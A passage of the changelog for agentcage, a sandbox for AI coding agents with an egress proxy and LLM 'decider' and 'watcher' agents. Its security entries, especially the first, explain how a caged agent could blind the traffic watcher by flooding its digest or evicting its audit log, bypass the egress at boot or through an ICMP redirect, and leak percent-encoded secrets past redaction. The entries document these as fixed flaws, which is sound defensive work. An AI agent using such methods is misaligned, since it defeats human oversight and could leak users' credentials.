with the new egress.
- **A cage could stop the traffic watcher from reviewing its traffic, in three ways.** (1) A Policy API request with a missing reason or an invalid domain was audited with the whole `domain` value, up to the 8 KiB body cap, before any rate limit; 200 such requests put megabytes of policy events into the watcher's digest, whose `max_digest_tokens` budget only trimmed capture samples. The provider rejected the prompt, the failed scan pushed the same records back, and every later scan failed on them: nothing was reviewed or revoked again. (2) The capture tail kept the newest `max_flows` lines before deduplication, so a few hundred identical harmless requests sent after an upload removed the upload from every digest. (3) `GET /v1/allowlist` and the Policy API rejections that return before the decider's bucket wrote one audit record per call with no limit, enough to evict the watcher's 5000-record ring and to fill `audit.jsonl` to its cap. Now a `domain` longer than 253 bytes (or holding control characters) is audited as a 64-character escaped preview with its `domain_length`, every string and map in the digest is bounded, and `max_digest_tokens` bounds the whole digest, with a `digest_truncated` marker for the model. A window whose review fails three times in a row is dropped instead of retried for ever, with a `high` finding ("watcher dropped unreviewed evidence after 3 failed scans") and a summary in the next digest. Capture lines are deduplicated first and then cut to `max_flows` by a seeded draw that keeps one sample per (host, method, path shape) group while the groups fit; when they do not, the digest says so and the watcher records a `medium` finding. Every audited Policy API route is behind a fixed limiter: 2 requests per second (burst 20) for `GET /v1/allowlist`, 1 per second (burst 20) for every `POST`, raised with `agents.decider.rate_limit` but never switched off by it. Over the limit the answer is `429` and the refusals are audited as one `policy_rate_limited` record a minute carrying a `suppressed` count. Operators will notice: an agent that polls the allowlist or retries rejected requests in a tight loop now gets `429`; `rate_limit.requests_per_second: 0` no longer makes the Policy API unlimited; during a provider outage the watcher reports dropped windows every third scan (review them by hand from `agentcage cage audit` and `cage har`); and the watcher's prompt changed. Rebuild cages with `agentcage cage update <name>` to get the new egress.

## [0.54.1] - 2026-10-31

### Security

- **apple-container: a cage could reach the internet past its egress right after it started, and then for five minutes per destination.** The cage microVM boots with a default route via the vmnet host gateway, which NATs to the internet. `cage-init.sh` only pointed it at the egress (stage B) after waiting for the egress and starting its DNS, but `cage start` had already returned and `cage exec` already worked, so whatever ran in that gap left through the gateway with no allowlist, secret injection or audit. The tail of those connections then reached the egress with no NAT state; the egress routed it back out of the interface it came in on and sent the cage an ICMP redirect naming the gateway, which the cage honoured for five minutes, so new connections to that host kept bypassing the egress. It showed as an API call that worked right after `cage start` and an identical one seconds later that failed with `401`: the injected credential's placeholder had reached the API unreplaced. Now `cage-init.sh` removes the boot-time default route and drops ICMP redirects before anything else (stage 0) and installs its OUTPUT lockdown there too (stage 0', formerly B'), the egress never sends a redirect, and `cage start` returns only once the cage's default route points at its egress. Run `agentcage cage update <name>` to rebuild existing cages with the new `cage-init.sh` and egress.

- **wasmtime 49.0.5 for custom inspectors** ([RUSTSEC-2026-0422](https://rustsec.org/advisories/RUSTSEC-2026-0422), [RUSTSEC-2026-0423](https://rustsec.org/advisories/RUSTSEC-2026-0423), [RUSTSEC-2026-0424](https://rustsec.org/advisories/RUSTSEC-2026-0424)). The egress runs custom inspectors on wasmtime, and 49.0.4 had three advisories against it; 49.0.5 fixes them. Rebuild cages with `agentcage cage update <name>` to get the new egress.

### Changed

- **Building from source needs Rust 1.99** (was 1.96), the current stable release. `install.sh --build` stops and asks for `rustup update stable` when it finds an older toolchain.

## [0.54.0] - 2026-10-28

### Added

- **`agentcage update` updates agentcage itself.** It downloads the latest release for this platform from GitHub (or the one named, `agentcage update 0.53.0`, which may be older), checks it against its published `.sha256`, checks that the new binary runs and reports that version, and renames it over the running binary. `--check` only reports whether an update is available. A binary installed by Homebrew or a system package manager is refused with the command that upgrades it there, and so is a cargo build. Cages are not touched; after an update it prints the `agentcage cage update <name>` that rebuilds each one with the new egress. `AGENTCAGE_REPO` selects another repository, as for `install.sh`.

- **Lifecycle controls for `agentcage run`, and age/dry-run filters for `agentcage cage prune`.** `run --keep` states the default explicitly and `run --rm` destroys the cage through `cage destroy`'s teardown when the session ends. `run --dry-run` renders and validates the same config a real run would use, prints the plan (name, isolation, image/build, project mount, allowlist, secrets, ports and commands) and exits without creating state, binding a port, building an image or starting the session. `cage prune --dry-run` lists exactly which cages would be removed without changing anything, and `cage prune --older-than DURATION` limits the candidates to cages stopped more than that long ago. Running, `service` and legacy cages remain excluded. Refs #558, #564.

- **`run` records why it kept the cage.** The default end-of-session output has a `Kept:` block naming the stopped cage, the per-cage data directory, the entries still in it and the exact `agentcage cage destroy <name> -y` command to remove it. `--rm` reports a partial teardown as a failure rather than as success.

- **`agentcage doctor --json`.** The doctor's checks are now also available as one JSON object (`schema_version: 1`, `command`, `ok`, `exit_code`, `summary` counts and a flat `checks` list of `section`/`id`/`name`/`level`/`hint`) for scripts that want to assert on a host rather than read it. `id` is the stable key (`podman`, `lima`, `port-8080`, ...); `name` is the message the check printed, versions and all. The human report and the exit status are unchanged. ([#570](https://github.com/agentcage/agentcage/issues/570))

- **`cage show --json`, `cage status --json` and `cage list --json`.** Each prints one object under the shared read-command envelope (`schema_version`, `command`, `ok`, `data`, `warnings`); `cage status NAME --json` is the `cage show` document and `cage status --json` without a name is the `cage list` document.

### Changed

- **`agentcage update NAME` no longer rebuilds a cage.** `update` was a top-level alias for `cage update`; it is now the command above. Use `agentcage cage update NAME`. Given a cage name, `agentcage update` exits with status 2 and prints that command.

- **`agentcage run` stops and keeps the cage by default, and the documentation now says so.** The deployment, named volumes, secrets and data directory survive a session exit, so the cage can be audited or started again. Earlier documentation claimed the cage and network were destroyed automatically; that was not what the binary did. Removal is explicit, with `agentcage cage destroy` or `agentcage cage prune`. Even `run --rm` deliberately retains the per-cage data directory — the policy audit trail, capture log, grants overlay and timing ledger on the container and vm backends — because ending a session must not erase the evidence of what happened in it; the command prints how to remove that directory by hand. `cage prune` retains the same directory for every cage it removes.

- **`cage show` / `cage status NAME` name what they used to only count.** The report still starts with the lines earlier releases printed, and now also names the cage's lifecycle and scaffold, its derived `10.89.x` subnet with the cage and egress static addresses, its data directory, every mount with its flags (bind mounts as written, named volumes and tmpfs labelled), the domains it allows or blocks and its passthrough domains, each expected secret with its **masked** placeholder (`agentcage:secret:KEY:****`; real values are never read), the traffic watcher's state and last scan, and how many of the most recent captured requests were blocked. Real secret values are never printed. ([#561](https://github.com/agentcage/agentcage/issues/561))

### Fixed

- **`agentcage run claude-code` works with only a subscription token.** The scaffold always declared an `ANTHROPIC_API_KEY` rule and `run` requires every declared secret, so a user with only `CLAUDE_CODE_OAUTH_TOKEN` hit a missing-secret error, while the scaffold README promised the token was wired in automatically. A scaffold can now list alternative credentials under `auth:` in `scaffold.yaml`. `run` needs one of them: the one given with `-s` (two is an error), else the first one the scaffold marks `from_env` that is exported. It renders the template with `{{ auth }}` so only that rule is emitted, and stores an environment value as `-s KEY=VALUE` would (the cage sees only the placeholder). claude-code reads only `CLAUDE_CODE_OAUTH_TOKEN` from the environment; an exported `ANTHROPIC_API_KEY` still has to be named with `-s`. The missing-secret error lists every alternative. `agentcage init` and configs rendered without a choice are unchanged. ([#559](https://github.com/agentcage/agentcage/issues/559))

- **`cage prune --older-than` trusts only a recorded stop time.** The filter fell back to `metadata.json`'s modification time when a cage had no `stopped_at`, which proves only that metadata was written: a cage that ran for a month and restarted five minutes ago could be selected by `--older-than 7d` and destroyed. A cage with no recorded stop time is now skipped. Every successful start path — `cage start`, `cage restart`, `cage update`, `cage restore` and the live-secret restart fallback — clears `stopped_at`, while a start that fails leaves it in place. `run` and `cage stop` continue to record it.

- **`cage show`'s blocked count no longer disappears on a log with large entries.** `recent_blocked` read a fixed 256 KiB tail of the capture log, so an entry larger than that (a body up to `capture.max_body_size`, 10 MiB by default) started the read mid-entry, was discarded as torn, and the newest blocked request went uncounted — `recent_blocked: null`, or `Blocked: 0 of the last N`. The tail read now grows backwards until it holds the 500-entry window or reaches the start of the file (capped at 64 MiB), keeps a line when the read happened to begin on a line boundary, and counts only lines that parse as capture entries.

- **`cage show --json` / `cage status NAME --json` agree with `cage list --json` on `status.state`.** A stopped interactive or ephemeral cage is `exited` in both documents, a stopped service is `stopped`; the printed `status.text` line is unchanged. An unreadable traffic-watcher state file is now reported in the document's `warnings` instead of only changing the state word.

- **`cage verify` says what to do about a failure.** Every `[FAIL]` is now followed by a `fix:` line: an exact command where the repair is the same on every host (`agentcage cage start NAME`, `agentcage cage update NAME`, `agentcage cage restart NAME`) or a docs link where it is host-specific (a rootful podman).

## [0.53.1] - 2026-10-25

### Fixed

- **`cage destroy` and `cage prune` say what they keep.** Both have always left the per-cage data directory (`$XDG_DATA_HOME/agentcage/<name>/`, default `~/.local/share/agentcage/<name>/`) in place, so the policy audit log outlives the command that removed the cage, but they did so silently. After the teardown they now print a `Kept:` block naming the directory and the entries still in it (`grants/`, `capture/`, `policy-audit.jsonl`, `timings/`, …); empty directories are not listed, and nothing is printed when there is no data directory. On `apple-container` the capture log lives under the apple state tree and is removed with it, so `capture/` is not reported as kept. What `destroy` removes is unchanged; remove the data directory by hand if a recreated cage of the same name should start without it. ([#423](https://github.com/agentcage/agentcage/issues/423))
- **`cage restore --name` sees `$VAR`-expanded `container.volumes` sources.** The clone volume-collision check read the raw `cage.yaml`, so a source such as `${VOL}:/data` named no volume and a clone could go ahead and mount a volume another cage owns or that already holds data. A source's `$VAR` and `${VAR}` references are now expanded against the host environment first, as the quadlet renderer does, in the archived config and in each deployed cage's; an unset variable is left in place and so names no volume, as before. Refs #464.
- **The first `cage update` after `cage create` no longer rebuilds an unchanged cage.** `cage create` wrote no `fingerprint.json`, so the first `cage update` found nothing to compare against, treated the cage as changed and rebuilt and restarted it. `cage create` now records the same fingerprint `cage update` writes after a successful deploy, so that first update reports `already up to date`. A failed create still records none, and `cage update` retries it in full.
- **`cage edit` keeps the comments and formatting of the stored `cage.yaml`.** A one-value edit used to re-render the whole document through the YAML emitter, dropping every comment and the operator's quoting and flow-style lists (#523). The edited text is now validated and saved as written; the document is re-rendered only when `cage edit` itself has to add a generated `secret_injection` placeholder. Other commands that change `cage.yaml` (`domain add/rm`, `secret set --declare`, `secret rotate`, `cage grants`) still re-render it.
- **`cage backup` and `cage restore` carry a `vm` cage's named volumes.** The volume export ran against the host's podman only, so a backup of a `vm` cage came out without its named volumes, said nothing about it, and a restore brought the cage back with them empty. The export and import now run in the cage's Lima VM. `cage backup` refuses a `vm` cage with named volumes whose VM is stopped, instead of writing a backup without them; start the cage and back up again. `cage restore` imports the volumes after the deploy, stopping only the cage's unit so the VM stays up; with `--no-start` the VM does not exist yet, so the volumes are not imported and the restore says so. ([#419](https://github.com/agentcage/agentcage/issues/419))

## [0.53.0] - 2026-10-24

### Added

- **The decider and the watcher can authenticate to Anthropic with a Claude OAuth token.** With `provider: anthropic`, an `api_key` that starts with `sk-ant-oat` (an OAuth access token from `claude setup-token`) is now sent as `Authorization: Bearer <token>` with `anthropic-beta: oauth-2025-04-20` instead of `x-api-key`; a Console API key (`sk-ant-api…`) is sent exactly as before. No config change is needed: the egress picks the header by the key's prefix. Whether a subscription or Enterprise OAuth token may be used outside Claude Code depends on your agreement with Anthropic. The egress binary changes, so the next `cage update` rebuilds the egress image.

- **`agents.decider.system_prefix` and `agents.watcher.system_prefix`.** Optional text sent verbatim ahead of the agent's own system prompt, kept separate from it: the first text block of `system` with `provider: anthropic`, the first `system` message with `openai` and `openrouter`. It is for providers or gateways that expect particular text first in the system prompt. Capped at 4096 characters like `context`. When unset, the request and `proxy-config.yaml` are unchanged.

### Removed

- **The `busybox` scaffold.** It could not run on apple-container, the macOS default: the image has no package manager, so the wrapper cannot install `capsh`, and cage-init's privilege drop needs it (busybox's own `setpriv` cannot clear the bounding set). Existing busybox cages keep their staged Containerfile and still run on the container and vm backends; `agentcage init --scaffold busybox` now reports an unknown scaffold.

### Changed

- **apple-container fails clearly on a base without `capsh`.** A custom image with neither apt nor apk (busybox, distroless) used to die at cage-init stage D with a misleading `getent: not found` / "no uid-1000 user"; it now says the base is not supported on apple-container and points to a Debian, Ubuntu or Alpine image, or `--isolation vm`.

### Fixed

- **The e2e suite no longer races on its temp files on macOS.** Several scripts asked `mktemp` for `/tmp/NAME-XXXXXX.yaml`-style names, but BSD `mktemp` only randomises `X`s at the very end, so every call got the same literal file and tests running in parallel failed with `mkstemp failed … File exists` (`harness_diagnostics::create_cage_success_stays_quiet` most often). They now use `e2e_mktemp NAME SUFFIX` from `tests/e2e/lib.sh`, and `cargo xtask check-invariants` refuses a suffixed `mktemp` template in a shell script.

- **The `debian` scaffold starts on apple-container.** Its start command copied the egress CA into `/usr/local/share/ca-certificates` as the uid-1000 workload and exited on the `Permission denied`; the copy is now best-effort, as `ubuntu`'s has been since #140. cage-init has already installed the CA.

- **OpenRouter requests now report the app name as `agentcage`.** The decider and watcher sent only `X-Title`, filled with the `User-Agent` value (`agentcage-policy-api`), so OpenRouter showed the app as `Unknown`: app attribution requires `HTTP-Referer`, and `X-Title` alone creates no app entry. Requests now send `HTTP-Referer: https://agentcage.ai` and `X-OpenRouter-Title: agentcage`, the current attribution headers; the descriptive `User-Agent` is unchanged. The egress binary changes, so the next `cage update` rebuilds the egress image.

- **The decider and the watcher work on current Claude models.** With `provider: anthropic` they forced their tool (`tool_choice: {type: tool}`), which Claude Sonnet 5.5 and Opus 5.5 reject with `400 tool_choice: type "tool" and "any" are not supported for this model`, so every decider request was denied and every watcher scan failed. They now send `tool_choice: {type: auto}`; both prompts already require exactly one tool call, and a reply without one is still treated as unusable (the decider denies, the watcher retries).

### Changed

- **`install.sh` installs the release's prebuilt binary by default, and `--build` builds from source.** The default downloads `agentcage-<version>-<target>.tar.gz` (egress embedded), checks its sha256 and installs no Rust toolchain, C linker or musl. `--build`, and any branch build (`AGENTCAGE_REF`, which has no release assets), builds the host *and* the egress it embeds from source at the same ref, adding the musl Rust target with rustup and a C toolchain for it: `musl-gcc` from the distro on Linux; on macOS, rustup's `rust-lld` and `llvm-tools` with Xcode's `clang`, so branch builds now work on macOS too.

- **The fuzz targets and the OpenClaw E2E phase now run weekly only.** `.github/workflows/fuzz.yml` ran eight targets for 90 s each, one after another, on every pull request, which made it the slowest PR check (14-21 min); it now runs only in its existing Monday run, at ten minutes per target. `E2E OpenClaw (Phase 8)` tests against the floating `ghcr.io/openclaw/openclaw:latest` image, so it moved out of `.github/workflows/e2e.yml` (pull requests, master and nightly) into its own `.github/workflows/e2e-openclaw.yml`, which runs on Mondays. Both can still be started by hand with `workflow_dispatch`.

- **CI caches the Rust build with `Swatinem/rust-cache` instead of plain `actions/cache`.** The old keys hashed `rust-toolchain.toml`, which says only `stable`, so a job on a runner image with a newer stable rustc got an exact cache hit and then recompiled every dependency (about 215 crates, 2-4 min). The three E2E jobs also shared one entry that whichever finished first overwrote, and entries were never pruned, growing past 5 GB and evicting each other near the repository's 10 GB limit. The cache key now covers the installed rustc versions and the job, `target/` is pruned to the current dependencies before saving, and only `master` saves; pull requests restore from it. This covers `.github/workflows/rust.yml`, `e2e.yml`, `e2e-openclaw.yml` and the fuzz build in `fuzz.yml`, where `cargo-fuzz` is now cached too.

### Security

- **`rustls-webpki` 0.103.16, `wasmtime` 49.0.4 and `webpki-roots` 1.0.10** (RUSTSEC-2026-0382, RUSTSEC-2026-0378, RUSTSEC-2026-0379, RUSTSEC-2026-0381), in the root and fuzz lockfiles. The egress binary changes, so the next `cage update` rebuilds the egress image.

## [0.52.3] - 2026-10-18

### Security

- **The egress proxy now redacts and policy-matches percent-encoded spellings of a secret.** A value whose bytes are all URL-unreserved (`A-Za-z0-9-._`, e.g. `sk-or-v1-…`) got no escape pattern, so a server echo that percent-encoded those bytes (`%73%6B…`) survived response redaction and decoded back to the secret, and the same encoded spelling slipped past the outbound secret-policy check to a host outside the rule's `inject_to`. Every byte now carries a `%XX` alternative and the response/policy prefilters fire on the literal anchor *or* any `%`. Double percent-encoding (`%25%37…`) is still not matched. The egress binary changes, so the next `cage update` rebuilds the egress image.


### Fixed

- **The fuzz workspace's `Cargo.lock` is refreshed and guarded against drift.** It still pinned `rustls` 0.23.45 and `wasmtime` 49.0.2 (RUSTSEC-2026-0346…0349 and RUSTSEC-2026-0353…0364), which the root lock had already moved past; the fuzz lock now matches the root (`rustls` 0.23.46, `wasmtime` 49.0.3, `cranelift-*` 0.136.3). Because `cargo-fuzz` shells out to a plain `cargo build` with no `--locked`, `.github/workflows/fuzz.yml` now fails the job when the lock is stale before the build or rewritten by it.

## [0.52.2] - 2026-10-17

### Changed

- **The declared MSRV is now Rust 1.96, matching what the workspace actually needs.** `rust-version` said 1.85, but `wasmtime 49` (a dependency of `agentcage-egress`) requires 1.96, so the resolver under the old floor would have downgraded `time` and other crates to an older tree than the one the workspace builds. The declaration, `install.sh`'s minimum-toolchain check and the install docs now say 1.96.

- **Dependencies are refreshed to the latest Rust 1.96-compatible versions.** With the MSRV floor corrected, a plain `cargo update` no longer downgrades crates to fit a floor the workspace cannot meet. Notable jumps: `pem` 3.0.6 → 4.0.0, `yasna` 0.5.2 → 0.6.0, `wit-bindgen` 0.46.0 → 0.57.1, `wasip2` 1.0.1 → 1.0.4, `time` 0.3.47 → 0.3.55 and `rcgen` 0.14.7 → 0.14.10, alongside patch bumps across the tree. No `deny.toml` ignores were added. The egress binary changes, so the next `cage update` rebuilds the egress image.

## [0.52.1] - 2026-10-17


### Fixed

- **`cage destroy --keep-secrets` now actually keeps the cage's secrets at rest.** The whole deployment directory was removed unconditionally, taking `creds/<KEY>.cred` — the container backend's encrypted systemd-creds store — with it, so only the podman secret survived. A later `cage create` re-adopted that secret, but the at-rest store the flag exists to preserve was gone. The directory is now pruned instead, keeping `creds/`, `secret_keys.json` and `pending_secrets.json`; the stored `cage.yaml` still goes, so the leftover directory is not an addressable cage and a recreate re-adopts the kept values.

### Security

- **`rustls` and `wasmtime` are upgraded for RustSec advisories published after the last release.** `rustls` 0.23.45 → 0.23.46 fixes RUSTSEC-2026-0346, RUSTSEC-2026-0347, RUSTSEC-2026-0348 and RUSTSEC-2026-0349; `wasmtime` 49.0.2 → 49.0.3 fixes RUSTSEC-2026-0353 through RUSTSEC-2026-0364, with `cranelift-*` 0.136.2 → 0.136.3. No `deny.toml` ignores were added. The egress binary changes, so the next `cage update` rebuilds the egress image.

## [0.52.0] - 2026-10-13

### Changed

- **BREAKING: the cage user in the `claude-code`, `codex` and `pi` scaffold images, and in the nested-podman image, is now `agent` (home `/home/agent`) instead of `node` (home `/home/node`).** The user was only called `node` because the images used to build `FROM node:22-slim`, which ships one; with those images now on `debian:stable-slim` and without Node.js, the name only misled. The new user is `agent`, uid/gid 1000, home `/home/agent` (mode 0755), shell `/bin/bash`; there is no `/home/node` compatibility symlink. The scaffolds' commented-out mount examples, the agentcage brief and skill locations (`/home/agent/.claude`, `/home/agent/.codex`, `/home/agent/.pi`, `/home/agent/.agents`) and the nested image's rootless podman setup (`/etc/subuid`, `/etc/subgid`, `~/.config/containers`) follow the new name. The `openclaw` scaffold is unchanged: it builds from upstream's `ghcr.io/openclaw/openclaw` image, which ships its own `node` user. **Migration:** in a `cage.yaml` for one of these scaffolds, move every mount, named-volume and tmpfs target from `/home/node/...` to `/home/agent/...` (for example `~/.claude:/home/node/.claude:rw` becomes `~/.claude:/home/agent/.claude:rw`), and change any `HOME` or path in `env`, `exec_aliases` or scripts the same way, then `agentcage cage update <name>`. The uid stays 1000, so files a cage already wrote to the host keep the same owner and need no `chown`.

- **`cage update` now rebuilds a cage whose base image moved, and restarts it only when the rebuilt image changed.** Before, an update with unchanged inputs stopped at "already up to date", so a running cage never picked up a new `alpine:3` egress base. Now, when the inputs are unchanged and the cage is running, `cage update` asks the registry for the current manifest of each base image (`podman manifest inspect`, or for a single-image manifest a throwaway `podman manifest create … docker://<ref>`; neither pulls layers): the `FROM` images of the egress and of the cage's Containerfile (multi-stage and `ARG`s resolved; `localhost/`, digest-pinned and `scratch` bases skipped), or the cage's image when it is pulled rather than built. A base has moved when the registry's per-platform manifest digest differs from the local image's. Only the image whose base moved is rebuilt or re-pulled. The cage restarts only if the image a running container was started from is no longer the one its tag names; a rebuild that comes out identical prints `Image unchanged; not restarting`. `--pull` and `--no-cache` follow the same restart rule, and so does an update where only an image identity changed since the last one (another cage's update rebuilt the shared egress image, or a base was pulled); any other changed input, or `--force`, still restarts. If the registry cannot be reached, `cage update` warns once and treats the bases as unchanged. **This means a plain `cage update` now contacts the registry, and can restart a running cage when a base image has a newer version.** The new `--no-pull` flag skips the registry entirely (offline use, or to keep images fixed); it cannot be combined with `--pull`. Previously `cage update` pulled the cage Containerfile's base images (`podman pull`) before comparing inputs; it now only reads their manifests, so nothing is downloaded unless a base moved. On the vm backend the check and the rebuild run inside the guest, and the guest restarts only if an image changed. The apple-container backend is unchanged: `container` cannot read a remote digest without pulling, so it keeps pulling the cage image's upstream references (now skipped with `--no-pull`) and rebuilds the egress only with `--pull` or `--no-cache`.

- **Image builds pick up a newer base image.** On the container and vm backends every image build (the egress image, the cage image on `cage create` / `cage update`, and the scaffold images `init` builds) now runs `podman build --pull=newer`: podman asks the registry about the `FROM` image and pulls it only when the registry has a newer one, so a floating base tag gets its security fixes on the next build instead of staying at whatever was first pulled. A build therefore checks the registry; when the registry cannot be reached it uses the local image, as before. `--pull` still means `--pull=always`. The apple-container backend is unchanged (`container build` has no equivalent; `--pull` still pulls there). This refreshes an image only when a build runs: `cage create` always builds, `cage update` builds when the cage's inputs changed or with `--force` / `--pull` / `--no-cache`, and `init` skips a scaffold image that already exists.

- **The egress image is now built on Alpine (`alpine:3`) instead of `debian:trixie-slim`, for a smaller attack surface.** The base is a floating tag rather than a digest pin, so a rebuild can pick up Alpine's security fixes. The image is about a third of its previous size (48 MB instead of 139 MB, 18 MB of it the `agentcage-egress` binary) and carries 28 packages instead of 116: `dnsmasq`, `iptables` (still the nf_tables backend, as before), `tini`, util-linux `setpriv`, `ss` from iproute2, and the Alpine base, whose busybox provides the shell and the remaining utilities. `jq`, `procps`, the rest of `util-linux`, `iproute2` and `libcap2-bin` are gone: nothing in the image used `jq`, busybox covers `ip`, `sysctl` and `pgrep`, and `setcap` is only needed while the image is built. The supervisor now sets the address-space limits of `dnsmasq` and the egress with the shell's `ulimit -v` instead of `prlimit`, with the same limits, so the image does not have to carry util-linux's `prlimit` and the ten libraries it pulls in. Nothing changes for a cage: the next `cage create` or `cage update` builds the new image, under a new tag, and an existing cage keeps its CA and logs. Debugging inside the egress changes slightly: `cage shell <name> -s egress` now opens busybox `sh` (there is no `bash`), `jq` is gone, and `ps`, `pgrep` and the coreutils are busybox's.

- **The `claude-code` scaffold image is built on `debian:stable-slim` instead of `node:22-slim`, and installs Claude Code as Anthropic's native binary instead of from npm.** The image now uses the same base as the `debian` scaffold. Claude Code's npm package requires Node 22 or newer (`engines.node >= 22`), and Debian stable ships Node 20.19, so the npm route would have meant a third-party Node repository. The native binary needs no Node runtime at all, and the npm package only wrapped it anyway. The `Containerfile` downloads it from `downloads.claude.ai` and checks it the way Anthropic documents: the release `manifest.json` must be signed by the Claude Code release key, whose fingerprint (`31DDDE24DDFAB679F42D7BD2BAA929FF1A7ECACE`) is pinned in the `Containerfile`, and the binary's SHA-256 must match the manifest. It does not pipe an installer into a shell or add an apt repository. `gnupg` and `jq` are only installed in a throwaway build stage. The `node` user (uid/gid 1000, home `/home/node`, mode 0755) is now created explicitly, so existing `~/.claude:/home/node/.claude` mounts keep working. The image no longer contains Node.js, npm, yarn or corepack. If a workspace needs them, add Debian's `nodejs npm` to the `Containerfile`. The new `CLAUDE_CODE_VERSION` build argument selects the release channel or version: `latest` (the default, matching the old npm install), `stable`, or an exact version. The image sets `DISABLE_AUTOUPDATER=1`, because the in-cage updater can't reach `downloads.claude.ai` through the allowlist. To update Claude Code, rebuild the image with `agentcage cage update <name> --no-cache`. The image shrinks from about 1.01 GB to 753 MB.

- **The `codex` scaffold builds from `debian:stable-slim` and no longer ships Node.js.** Codex is a static Rust binary and its npm package only wraps it, so the image now installs upstream's standalone release package (`codex-package-<arch>-unknown-linux-musl.tar.gz`, the artifact upstream's own `install.sh` uses) instead of running `npm install -g @openai/codex` on `node:22-slim`. The build takes the latest release, as before, and checks the tarball against the SHA-256 that the release publishes in `codex-package_SHA256SUMS`; set `CODEX_VERSION` in the `Containerfile` to pin a release. The image keeps the `node` user (UID/GID 1000, home `/home/node`), so existing `~/.codex:/home/node/.codex` mounts keep working, and keeps `git`, `curl`, `openssh-client`, `build-essential`, `python3`, `ripgrep` and `fd`. It no longer has `node`, `npm`, `npx`, `yarn` or `corepack`: if your workflow needs them, add Debian's `nodejs` and `npm` packages to the `Containerfile`. The image shrinks from 1.27 GB to 949 MB. Existing codex cages pick this up on a full rebuild (`agentcage cage update --pull --no-cache`), which is also how to get a newer Codex release later.

- **The `pi` scaffold builds from `debian:stable-slim` instead of `node:22-slim`.** Pi now comes from upstream's latest standalone Linux release (one executable with the Bun runtime bundled), checked against the release's `SHA256SUMS`; set the `PI_VERSION` build arg to build a specific release. It used to be installed from npm, which pulls unpinned transitive dependencies from the registry. Debian stable's `nodejs` (20.19) is older than the Node 22.19 Pi requires, so the image no longer ships Node.js, npm, npx, yarn or corepack: an agent that runs `npm install` in the workspace, or installs Pi packages from npm, needs Node.js added to the `Containerfile`. The agent still runs as `node` (uid 1000, home `/home/node`), so existing `cage.yaml` files and `~/.pi` mounts work unchanged. The image shrinks from 845 MB to 611 MB. Existing cages keep their current image until it is rebuilt.

- **`agentcage scaffold create` starts new scaffolds from `debian:stable-slim`.** The starter template built from `alpine:3.21`; its `Containerfile` is now `FROM docker.io/library/debian:stable-slim` with `ca-certificates` and `curl` from apt, a floating tag so rebuilds pick up security updates. The starter's exec alias and help use `bash` instead of `sh`, and its build step adds the capabilities apt needs to drop to the `_apt` user. Existing scaffolds are not changed.


### Fixed

- **`cage edit` now points a `container:` change at `agentcage cage update`, not `agentcage cage restart`.** Every key `cage edit` could not apply live was reported as "Needs restart", but `cage restart` only rewrites `proxy-config.yaml` and the DNS allowlist and starts the units already installed; it never re-renders the units from `cage.yaml`. So a changed volume, image, env var, user, memory or CPU limit, tmpfs or command was saved, the operator ran the suggested restart, and the cage came back with the old setting. Keys rendered into the units (`container`, `lifecycle`, `ports`, `dns_servers`, `secrets`, `apple_container_autostart`, and any key `cage edit` does not know) are now listed under "Needs update" with `agentcage cage update NAME`, which re-renders them; its change detection covers the stored `cage.yaml`, so no `--force` is needed. "Needs restart" now lists only `egress`, which a restart does apply. `exec_aliases`, `help`, `scaffold` and `log_allowed` are reported as live: nothing has to be restarted for them.

- **The egress no longer runs out of memory on a crafted zstd response.** `ruzstd`, which the egress uses to decode `zstd`-encoded bodies, is upgraded from 0.8.2 to 0.9.1 for RUSTSEC-2026-0344: a compressed input under 128 KB could make one block expand to gigabytes, so an upstream server could take down a cage's egress with a single response. The egress image changes, so the next `cage update` rebuilds it.

- **`agentcage init` no longer crashes on a Containerfile with non-ASCII text.** Checking whether the Containerfile already `COPY`s a file sliced each line's first four bytes, so a line whose fourth byte fell inside a multi-byte character, such as a `# ── Stage 1` comment, panicked with "end byte index 4 is not a char boundary". Such a line is now simply not a `COPY`. The same kind of slice is fixed in two other parsers: an ISO timestamp with a multi-byte character inside a date or time field (in `--since` or a capture entry) is now rejected as unparseable instead of panicking, and so is a TLS certificate validity time with one.

- **The traffic watcher no longer flags every long-lived runtime grant as unexplained.** Its digest listed runtime grants by domain only, and the Policy API records that explain a grant reach it only during the window in which the grant was made. A grant made days earlier therefore looked unexplained on every scan: a cage with one standing grant could collect a finding about it most scans, some rated `high` as a suspected look-alike domain, even though the decider's reasoning was recorded in `grants.yaml`. The digest now carries a `grant_provenance` list with each grant's `granted_at`, `expires_at`, `source` and recorded `reason`, the reason cut to 300 characters. The system prompt explains that list. A missing `policy_event`, or a standing grant that saw no traffic in the window, is no longer by itself treated as evidence. The rationale is still treated as untrusted and checked against how the domain is used.

## [0.51.2] - 2026-10-12


### Fixed

- **Stopping or restarting a cage no longer fails its egress unit.** The egress supervisor had no SIGTERM handler, so on every stop the shell died of the signal and the container exited 143: systemd marked `<name>-egress.service` failed (`Result=exit-code`) and fired any `OnFailure=` alert, on every routine `cage stop`, `cage restart` or `cage update`. The supervisor now passes SIGTERM on to the egress and dnsmasq, waits for them, and exits 0. The egress image changes, so the next `cage update` rebuilds it and restarts the egress once.

## [0.51.1] - 2026-10-12

### Changed

- **Documented: since 0.51.0 an agent's `timeout_seconds` bounds the whole LLM reply.** The decider and watcher calls are bounded per step (connect, send, response headers, whole reply body); the previous egress bounded each socket read, so a provider that sent its headers at once and kept the connection busy while a reasoning model thought never timed out. A reasoning model that takes longer than the default (decider 15 s, watcher 30 s) to finish now fails with `llm error: timeout: receive body`, which denies the domain request or skips the scan. Raise `agents.decider.timeout_seconds` / `agents.watcher.timeout_seconds` for such a model. The configuration reference and the code comment that said otherwise are corrected.


### Fixed

- **A cage restarts cleanly after an unclean stop.** The cage container's hostname is now the cage name instead of podman's default, the container ID, which changes on every start. A workload that records its owner as "pid P on host H" (a lock file, or OpenClaw's gateway owner lease) could never recognise its predecessor as dead after a kill, so it waited out the record's expiry: an OpenClaw cage stopped mid-work crash-looped for five minutes before its gateway would start again. With a stable hostname the new process sees the old owner is gone and takes over at once.
- **The cage gets the stop budget its unit declares.** `container.timeout_stop_sec` (default 30) set systemd's `TimeoutStopSec`, but the unit stops the container with `podman rm -f`, which sent SIGKILL after podman's own 10-second default, so a workload draining in-flight work on SIGTERM was killed after 10 s whatever the setting said. The cage now runs with `--stop-timeout` a little under `timeout_stop_sec` (25 s by default), and podman, not systemd, does any killing. A cage with `timeout_stop_sec: null` keeps podman's default. Each cage's unit changes, so the next `cage update` restarts it once.

## [0.51.0] - 2026-10-12

